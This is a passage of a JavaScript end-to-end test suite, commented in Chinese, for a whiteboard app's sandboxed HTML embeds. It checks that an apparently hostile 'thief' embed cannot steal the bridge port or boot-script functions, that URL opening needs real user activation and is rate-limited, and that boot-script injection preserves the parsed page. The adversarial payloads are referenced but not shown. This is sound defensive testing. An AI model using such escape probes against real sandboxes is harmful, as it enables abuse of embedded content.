    await go(BOARD);
    const now = await become('写明没跑', (seen) => seen.a?.says);
    same([now.a.still, now.a.says, now.a.live], ['甲的静态样子', '后台没回应，先没跑', false], '记不上的时候');
    same((await h.shownIds()).sort(), ['a', 'note'], '白板上的东西');
    await rm(book, { recursive: true, force: true });
    await live('a');
    return '记不上时不跑；能写了以后自己跑起来';
  });

  await step('embed-leave', '框又响一次 load：网页还在的照样跑，走掉的才停；载入完又重写自己的，键盘、链接照样管得住', async () => {
    const own = (title, code) => `<!doctype html><title>${title}</title><p>在</p><script>onload=function(){setTimeout(function(){${code}},1500)}</script>`;
    const wrote = `<input id=i style="display:block;width:100%;height:60px"><a id=out href="https://example.com/again" style="display:block;height:60px">网上的</a><scr'+'ipt>i.oninput=function(){boardEmbed.save({text:i.value})}</scr'+'ipt>`;
    await open({ open: own('先打开再写', `document.open();document.write('${wrote}');document.close()`), away: own('走掉', "location.href='data:text/html,x'"), stay: A, write: own('直接写', `document.write('${wrote}');document.close()`) });
    await live('stay', 'open', 'write', 'away');
    const first = await ran('stay');
    // WebKit 里滚到 #、跳走被拦下都会让外面再响一次；Chrome 不响，这里替它响。
    await ev(`document.querySelector('[data-wb-id="stay"] iframe').dispatchEvent(new Event('load')); 0`);
    const gone = await until('走掉的停了', () => ev(`document.querySelector('[data-wb-id="away"] .pf-stopped')?.innerText`), 15_000);
    must(gone.includes('跳转到了其他页面'), '停掉的说法', gone);
    await sleep(3000);
    const now = await cards();
    same(['stay', 'open', 'write'].map((id) => now[id].live), [true, true, true], '还在的几张');
    same((await state('stay')).state, first, '还在的那张重来过，存的数');
    for (const id of ['open', 'write']) {
      await escape();
      await h.mouseClick(await h.center(`[data-wb-id="${id}"] .wb-html-tab`));
      await until('选中了', () => ev(`document.querySelector('[data-wb-id="${id}"]').hasAttribute('data-wb-live')`));
      const frame = await inside(id);
      await frame.ev('i.focus(); 0');
      await frame.type('零');
      await frame.click('#i');
      await until('键盘到了框里', () => ev(`document.activeElement?.tagName === 'IFRAME'`));
      await frame.type('一');
      await until('字打进去了', async () => (await kept(id))?.text, 5000);
      const opened = h.bridgeOpens.length;
      await frame.click('#out');
      await until('桥收到 open', async () => h.bridgeOpens.length > opened);
      same(h.bridgeOpens.slice(opened), ['https://example.com/again'], '交出去的');
      await frame.key('rawKeyDown', 'Escape', 27);
      await until('键盘还给白板', () => ev(`document.activeElement?.tagName !== 'IFRAME'`));
      await frame.type('二');
      await sleep(700);
      same((await kept(id)).text, '一', '框里收到的字');
    }
    await escape();
    return gone.split('\n')[0];
  });

  /** 单独选中 `id`，点按到得了框里。 */
  const use = async (id) => {
    await h.mouseClick(await h.center(`[data-wb-id="${id}"] .wb-html-tab`));
    await until('选中了', () => ev(`document.querySelector('[data-wb-id="${id}"]').hasAttribute('data-wb-live')`));
  };

  await step('embed-steal', '网页自己的脚本偷不到口子，也偷不到引导脚本的函数，没人点就开不了网址；人点的链接照开，恰好一次', async () => {
    const opened = h.bridgeOpens.length;
    const opens = () => h.bridgeOpens.slice(opened);
    await open({ thief: THIEF, ...STEALS });
    await live('thief', ...Object.keys(STEALS));
    // 几种要外面先动一下才碰得到的：框又响一次 load（问它还是不是原来那一页）、在外面按一下（告诉它出来了）。
    await ev(`document.querySelector('[data-wb-id="thief"] iframe').dispatchEvent(new Event('load')); 0`);
    await use('thief');
    await escape();
    await sleep(3000);
    same({ got: (await kept('thief'))?.got ?? [], opened: [...new Set(opens())] }, { got: [], opened: [] }, '偷到的、开了的');
    await use('thief');
    const frame = await inside('thief');
    await frame.click('#out');
    await until('桥收到 open', async () => opens().length > 0);
    await sleep(1500);
    same(opens(), ['https://example.com/real'], '点了正常的链接');
    await frame.click('#blank');
    await sleep(3000);
    same(opens(), ['https://example.com/real'], '又点了空白处');
    must((await cards()).thief.live, '偷口子的那张没了');
    await escape();
    return '口子、函数一样没偷到；点链接开了一次，点空白处不开';
  });

  await step('embed-stolen', '就算口子到了网页手里：没人动手，外面一个也不开；人动过手，几张卡片加起来一秒也最多开一个，浏览器不算动过手了就停', async () => {
    net.beforeEmbed = async (path) => new Response(GIVEN(path.includes('/two/') ? 'two' : 'one'), { headers: { 'content-type': 'text/html; charset=utf-8' } });
    await open({ one: A, two: B });
    await live('one', 'two');
    // 换白板时人点过，浏览器还算他动过手（Chrome、WebKit 都是 5 秒）：等它过去，后面量的才是没人动手。
    const over = () => until('不算动过手了', async () => !(await ev('navigator.userActivation.isActive')), 15_000);
    await over();
    let opened = h.bridgeOpens.length;
    const opens = () => h.bridgeOpens.length - opened;
    await sleep(3000);
    same(opens(), 0, '没人动手的 3 秒里开了几个');
    await use('one');
    await over();
    opened = h.bridgeOpens.length;
    const from = Date.now();
    await (await inside('one')).click('#blank');
    await until('开了一个', async () => opens() > 0, 5000);
    await over();
    const [count, took] = [opens(), Date.now() - from];
    must(count <= Math.floor(took / 1000) + 1, '点了一下空白处，开得比一秒一个快', { count, took });
    await sleep(2000);
    same(opens(), count, '不算动过手以后又开了');
    await escape();
    return `没人动手 3 秒开了 0 个；点一下空白处，两张卡片一起要，${(took / 1000).toFixed(1)} 秒里一共开了 ${count} 个，然后停了`;
  });

  await step('embed-boot', '加上引导脚本以后，浏览器读出来的还是原来那棵树：第一个跑的是它，都是标准模式；各种开头和随机组合', async () => {
    const pick = (list) => list[Math.floor(Math.random() * list.length)];
    const parts = {
      start: ['', '\ufeff', ' \n', '<!-- 说明 -->', '<!-->', '<!---->\t', '<?xml version="1.0"?>', '<!ELEMENT x>', '<!-- a --!> '],
      type: ['', '<!doctype html>', '<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">', '<!doctype html>\n<!-- 后面 -->\n'],
      html: ['', '<html>', '<HTML lang=zh>', "<html data-a='>' lang=\"zh\">\n", '<html\n class = x >', '<html data-ca-n="1" lang="zh">'],
      head: ['', '<head>', '<HEAD profile=">">\n', '<head data-ca-n="2"><!-- 头里 -->', '<!-- 前 --><head>', '</head>', '<header>不是 head</header>'],
      rest: ['<title>题</title><p>正文', '<meta charset=utf-8><style>p{color:red}</style></head><body class=a><p>正文</p></body></html>', '字在最前面', '<body onload="1"><p>正文', '<script>var a="</head>"</script><p>正文', '', '<link rel=stylesheet href=x.css><base href=y><p>正文', '<noscript><p>没有脚本</p></noscript>', '<frameset><frame></frameset>', '</p>怪的', '<svg><title>图</title></svg>', '<template><p>模板</p></template>正文'],
    };
    const texts = parts.rest.flatMap((rest) => parts.type.map((type) => type + rest));
    for (let n = 0; n < 400; n += 1) texts.push(['start', 'type', 'start', 'html', 'start', 'head', 'rest'].map((one) => pick(parts[one])).join(''));
    const differ = await ev(`((pairs) => pairs.map(([text, given]) => {
      const read = (text) => new DOMParser().parseFromString(text.replace(/^\\ufeff/, ''), 'text/html'); // 开头的 BOM 真的取来时解码就去掉了
      const was = read(text), now = read(given), first = now.querySelector('script'), boot = first?.textContent.includes('boardEmbed') ?? false;
      first?.remove();
      const own = now.childNodes.length && [...now.childNodes].filter((node) => node.nodeType !== 10).map((node) => node.outerHTML ?? '<!--' + node.data + '-->').join('');
      const before = [...was.childNodes].filter((node) => node.nodeType !== 10).map((node) => node.outerHTML ?? '<!--' + node.data + '-->').join('');
      return boot && now.compatMode === 'CSS1Compat' && own === before ? null : { text, boot, mode: now.compatMode, was: before.slice(0, 200), now: own.slice(0, 200) };
    }).filter(Boolean))(${JSON.stringify(texts.map((text) => [text, withBoot(text)])).replaceAll('<', '\\u003c')})`);
    same(differ.slice(0, 3), [], `${differ.length} 份读出来不一样`);
    return `${texts.length} 份都一样`;
  });

  await go('sample.board.json');
  await rm(book, { recursive: true, force: true });
}
